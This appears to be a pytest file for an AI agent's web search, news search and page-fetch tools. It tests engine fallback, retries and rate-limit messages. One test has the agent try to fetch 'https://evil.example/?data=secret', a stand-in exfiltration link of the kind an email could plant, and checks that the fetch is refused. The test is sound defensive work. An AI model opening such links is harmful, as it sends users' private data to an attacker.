# ruff: noqa: F811
"""Web and news search through a chain of engines, and reading a page it found (To do 27)."""

from typing import Any

import pytest
from fastapi.testclient import TestClient

from nexusai.modules.agent import results, web
from nexusai.modules.agent.providers import ToolCall
from test_agent_work import (
    Script,
    app_config,  # noqa: F401
    client,  # noqa: F401
    fake,  # noqa: F401
    script,  # noqa: F401
)
from test_chat_engine_tools import chat, new_session, use_tool


class FakeDDGS:
    """Stands in for the search engines, so no test reaches the web."""

    calls: list[tuple[str, str, dict[str, Any]]] = []
    fail: Exception | None = None
    # Fails only this many times, then answers, as DuckDuckGo often does with a new client.
    fail_times: int | None = None
    # Engines that have nothing, as an engine that turns a client away says it.
    empty: frozenset[str] = frozenset()

    def __init__(self, **_: Any) -> None:
        pass

    def text(self, query: str, **options: Any) -> list[dict[str, Any]]:
        FakeDDGS.calls.append(("text", query, options))
        if options.get("backend") in FakeDDGS.empty:
            from ddgs.exceptions import DDGSException

            raise DDGSException("No results found.")
        if FakeDDGS.fail and (FakeDDGS.fail_times is None or FakeDDGS.fail_times > 0):
            if FakeDDGS.fail_times is not None:
                FakeDDGS.fail_times -= 1
            raise FakeDDGS.fail
        return [
            {"title": f"Result {n}", "href": f"https://example.org/{n}", "body": "About it"}
            for n in range(10)
        ]

    def news(self, query: str, **options: Any) -> list[dict[str, Any]]:
        FakeDDGS.calls.append(("news", query, options))
        return [
            {"title": "Launch", "url": "https://news.example.org/a", "body": "It launched",
             "date": "2026-11-26T08:00:00", "source": "Example News"}
        ]  # fmt: skip

    def extract(self, url: str, fmt: str) -> dict[str, Any]:
        return {"url": url, "content": f"# Page at {url}\n\nIt says hello."}


@pytest.fixture(autouse=True)
def no_web(monkeypatch: pytest.MonkeyPatch) -> None:
    FakeDDGS.calls, FakeDDGS.fail, FakeDDGS.fail_times = [], None, None
    FakeDDGS.empty = frozenset()
    monkeypatch.setattr(web, "DDGS", FakeDDGS)
    monkeypatch.setattr(web, "_worked", {})


def test_web_search_uses_the_first_engine_and_pages(client: TestClient, script: Script) -> None:
    found = use_tool(client, script, ToolCall("w", "web_search", {"query": "kite launch"}))
    assert "Result 0 | https://example.org/0 | About it" in found
    assert "web_search with page=2 for more" in found
    kind, query, options = FakeDDGS.calls[-1]
    assert (kind, query, options["backend"], options["page"]) == (
        "text",
        "kite launch",
        web.TEXT_ENGINES[0],
        1,
    )


def test_news_search_can_be_limited_to_recent_news(client: TestClient, script: Script) -> None:
    found = use_tool(
        client, script, ToolCall("n", "news_search", {"query": "kite", "since": "week"})
    )
    assert "2026-11-26 | Example News | Launch | https://news.example.org/a" in found
    assert FakeDDGS.calls[-1][2]["timelimit"] == "w"


def test_a_page_opens_only_from_a_search_or_the_persons_own_message(
    client: TestClient, script: Script
) -> None:
    # A link in an email could carry private data out in its address.
    session = new_session(client)
    script.replies = [
        [ToolCall("w", "web_search", {"query": "kite"})],
        [ToolCall("f", "web_fetch", {"url": "https://example.org/3"})],
        [ToolCall("x", "web_fetch", {"url": "https://evil.example/?data=secret"})],
        [ToolCall("t", "tell", {"text": "ok"})],
    ]
    chat(client, session, "Look up kite")
    opened = script.requests[2].messages[-1].text
    refused = script.requests[3].messages[-1].text
    assert "It says hello." in opened
    assert refused.startswith("Not allowed:") and "web_search first" in refused

    given = use_tool(
        client, script, ToolCall("g", "web_fetch", {"url": "https://example.org/given"})
    )
    assert given.startswith("Not allowed:")
    session = new_session(client)
    script.replies = [
        [ToolCall("g", "web_fetch", {"url": "https://example.org/given"})],
        [ToolCall("t", "tell", {"text": "ok"})],
    ]
    chat(client, session, "Read https://example.org/given for me")
    answers = [request.messages[-1].text for request in script.requests]
    assert any("Page at https://example.org/given" in answer for answer in answers)


def test_an_engine_with_nothing_hands_over_to_the_next(client: TestClient, script: Script) -> None:
    # 2026-12-01: DuckDuckGo found nothing for every search, and the agent was told so.
    FakeDDGS.empty = frozenset(web.TEXT_ENGINES[:2])
    said = use_tool(client, script, ToolCall("w", "web_search", {"query": "kite"}))
    assert "Result 0" in said
    assert [call[2]["backend"] for call in FakeDDGS.calls] == list(web.TEXT_ENGINES[:3])


def test_no_results_anywhere_is_said_as_nothing_found(client: TestClient, script: Script) -> None:
    FakeDDGS.empty = frozenset(web.TEXT_ENGINES)
    said = use_tool(client, script, ToolCall("w", "web_search", {"query": "kite"}))
    assert "Not done" not in said
    # Nothing found is an answer: two engines saying so is enough, with no second round
    # (review 2026-12-02: it made eight requests and paused).
    assert len(FakeDDGS.calls) == web.ENOUGH_EMPTY


def test_a_refusal_from_every_engine_names_the_cause(client: TestClient, script: Script) -> None:
    from ddgs.exceptions import RatelimitException

    FakeDDGS.fail = RatelimitException("202 Ratelimit")
    said = use_tool(client, script, ToolCall("w", "web_search", {"query": "kite"}))
    # Every engine once, then the real reason (2026-11-28: a failure is its actual error).
    assert said.startswith(
        "Not done: web_search failed because The search engines said: 202 Ratelimit"
    )
    assert len(FakeDDGS.calls) == len(web.TEXT_ENGINES)
    assert results.cause_of_reply(said) == "limit"


def test_a_search_turned_away_at_first_is_tried_again(client: TestClient, script: Script) -> None:
    # Asked 2026-11-29: searches failed at first and worked when asked again by hand.
    from ddgs.exceptions import RatelimitException

    FakeDDGS.fail, FakeDDGS.fail_times = RatelimitException("202 Ratelimit"), 2
    said = use_tool(client, script, ToolCall("w", "web_search", {"query": "kite"}))
    assert "Result 0" in said and len(FakeDDGS.calls) == 3


def test_the_engine_that_found_something_is_asked_first_next_time(
    client: TestClient, script: Script
) -> None:
    # Review 2026-12-02: most searches should be one request, to the engine that works.
    FakeDDGS.empty = frozenset(web.TEXT_ENGINES[:1])
    assert "Result 0" in use_tool(client, script, ToolCall("a", "web_search", {"query": "kite"}))
    FakeDDGS.calls = []
    assert "Result 0" in use_tool(client, script, ToolCall("b", "web_search", {"query": "sail"}))
    assert [call[2]["backend"] for call in FakeDDGS.calls] == [web.TEXT_ENGINES[1]]


def test_an_engine_that_failed_while_others_found_nothing_is_nothing_found() -> None:
    # Nothing found is fine; an error is only the agent's when every engine failed.
    from ddgs.exceptions import DDGSException

    def work(engine: str) -> list[Any]:
        if engine == "a":
            raise ConnectionError("reset")
        raise DDGSException("No results found.")

    assert web._chain("text", ("a", "b", "c"), work) == []
